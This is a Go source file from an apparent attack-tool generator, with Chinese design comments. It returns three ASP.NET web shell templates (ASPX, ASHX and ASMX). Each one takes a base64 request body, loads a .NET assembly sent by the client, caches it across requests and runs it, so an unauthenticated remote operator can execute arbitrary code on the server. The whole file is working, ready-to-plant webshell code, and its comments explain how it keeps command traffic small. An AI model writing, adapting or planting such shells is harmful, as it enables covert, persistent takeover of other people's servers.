// .NET EVAL 无参 body 薄壳：目标端零编译，程序集由客户端预编译下发
// （Assembly.Load）。body 只有一段 base64 容器，没有任何请求参数；
// ASMX 的 <pass> 里放的也是这一个容器串。
//
// 两种容器形态（base64 解码后按首字节区分）：
//   - 'A' 全量：ASEX|u32 dllLen|dll|hex(slim ASEX) —— 加载并把 Assembly
//     按 DLL 哈希存入静态缓存（AppDomain 内跨请求存活）；
//   - 'C' 缓存令牌：C|dllHashHex(64)|hex(slim ASEX) —— 命中缓存直接执行；
//     未命中（AppDomain 回收等）回 ASPARTAME_NEED_DLL，客户端补发全量。
//
// 之后每条命令只需几百字符，不再每次重发 24KB DLL。
package generator

func aspxBodyShell() (string, error) {
	return `<%@ Page Language="C#" EnableViewState="false" %>
<%@ Import Namespace="System" %><%@ Import Namespace="System.Reflection" %>
<%@ Import Namespace="System.Text" %>
<script runat="server">
static Assembly _ca; static string _ch;
protected void Page_Load(object s,EventArgs e){
try{
byte[] raw=Request.BinaryRead(Request.TotalBytes);
if(raw.Length<8)return;
byte[] body=Convert.FromBase64String(Encoding.UTF8.GetString(raw).Trim());
if(body.Length<8)return;
Assembly a; string p;
if(body[0]==67){
if(body.Length<65)return;
string h=Encoding.UTF8.GetString(body,1,64);
if(_ca==null||_ch!=h){Response.Write("ASPARTAME_NEED_DLL");return;}
a=_ca;p=Encoding.UTF8.GetString(body,65,body.Length-65);
}else if(body[0]==65){
if(Encoding.ASCII.GetString(body,0,4)!="ASEX")return;
int cl=((body[4]&255)<<24)|((body[5]&255)<<16)|((body[6]&255)<<8)|(body[7]&255);
if(cl<0||8+cl>body.Length)return;
byte[] d=new byte[cl];Array.Copy(body,8,d,0,cl);
p=Encoding.UTF8.GetString(body,8+cl,body.Length-8-cl);
a=Assembly.Load(d);_ca=a;
using(System.Security.Cryptography.SHA256 s2=System.Security.Cryptography.SHA256.Create()){byte[] hb=s2.ComputeHash(d);StringBuilder sb=new StringBuilder();foreach(byte x in hb)sb.Append(x.ToString("x2"));_ch=sb.ToString();}
}else return;
object o=Activator.CreateInstance(a.GetType("Ae"),new object[]{p,System.IO.Path.GetDirectoryName(Request.PhysicalPath),a});
Response.Write((string)a.GetType("Ae").GetMethod("Run").Invoke(o,null));
}catch(Exception ex){Response.StatusCode=500;}
}
</script>
`, nil
}

func ashxBodyShell() (string, error) {
	return `<%@ WebHandler Language="C#" Class="Hx" %>
using System;
using System.Web;
using System.Reflection;
using System.Text;
public class Hx:IHttpHandler{
static Assembly _ca; static string _ch;
public bool IsReusable{get{return false;}}
public void ProcessRequest(HttpContext c){
try{
byte[] raw=c.Request.BinaryRead(c.Request.TotalBytes);
if(raw.Length<8)return;
byte[] body=Convert.FromBase64String(Encoding.UTF8.GetString(raw).Trim());
if(body.Length<8)return;
Assembly a; string p;
if(body[0]==67){
if(body.Length<65)return;
string h=Encoding.UTF8.GetString(body,1,64);
if(_ca==null||_ch!=h){c.Response.Write("ASPARTAME_NEED_DLL");return;}
a=_ca;p=Encoding.UTF8.GetString(body,65,body.Length-65);
}else if(body[0]==65){
if(Encoding.ASCII.GetString(body,0,4)!="ASEX")return;
int cl=((body[4]&255)<<24)|((body[5]&255)<<16)|((body[6]&255)<<8)|(body[7]&255);
if(cl<0||8+cl>body.Length)return;
byte[] d=new byte[cl];Array.Copy(body,8,d,0,cl);
p=Encoding.UTF8.GetString(body,8+cl,body.Length-8-cl);
a=Assembly.Load(d);_ca=a;
using(System.Security.Cryptography.SHA256 s2=System.Security.Cryptography.SHA256.Create()){byte[] hb=s2.ComputeHash(d);StringBuilder sb=new StringBuilder();foreach(byte x in hb)sb.Append(x.ToString("x2"));_ch=sb.ToString();}
}else return;
object o=Activator.CreateInstance(a.GetType("Ae"),new object[]{p,System.IO.Path.GetDirectoryName(c.Request.PhysicalPath),a});
c.Response.Write((string)a.GetType("Ae").GetMethod("Run").Invoke(o,null));
}catch(Exception ex){c.Response.StatusCode=500;}
}
}
`, nil
}

func asmxBodyShell() (string, error) {
	return `<%@ WebService Language="C#" Class="We" %>
using System;
using System.Web;
using System.Web.Services;
using System.Reflection;
using System.Text;
[WebService(Namespace = "http://tempuri.org/")]
[WebServiceBinding(ConformsTo = WsiProfiles.BasicProfile1_1)]
public class We : WebService {
static Assembly _ca; static string _ch;
[WebMethod]
public void Run(string pass){
try{
byte[] body=Convert.FromBase64String(pass==null?"":pass.Trim());
if(body.Length<8)return;
Assembly a; string p;
if(body[0]==67){
if(body.Length<65)return;
string h=Encoding.UTF8.GetString(body,1,64);
if(_ca==null||_ch!=h){HttpContext.Current.Response.Write("ASPARTAME_NEED_DLL");return;}
a=_ca;p=Encoding.UTF8.GetString(body,65,body.Length-65);
}else if(body[0]==65){
if(Encoding.ASCII.GetString(body,0,4)!="ASEX")return;
int cl=((body[4]&255)<<24)|((body[5]&255)<<16)|((body[6]&255)<<8)|(body[7]&255);
if(cl<0||8+cl>body.Length)return;
byte[] d=new byte[cl];Array.Copy(body,8,d,0,cl);
p=Encoding.UTF8.GetString(body,8+cl,body.Length-8-cl);
a=Assembly.Load(d);_ca=a;
using(System.Security.Cryptography.SHA256 s2=System.Security.Cryptography.SHA256.Create()){byte[] hb=s2.ComputeHash(d);StringBuilder sb=new StringBuilder();foreach(byte x in hb)sb.Append(x.ToString("x2"));_ch=sb.ToString();}
}else return;
object o=Activator.CreateInstance(a.GetType("Ae"),new object[]{p,System.IO.Path.GetDirectoryName(HttpContext.Current.Request.PhysicalPath),a});
HttpContext.Current.Response.Write((string)a.GetType("Ae").GetMethod("Run").Invoke(o,null));
}catch(Exception ex){HttpContext.Current.Response.Write("ERR:"+ex.Message);}
}
}
`, nil
}
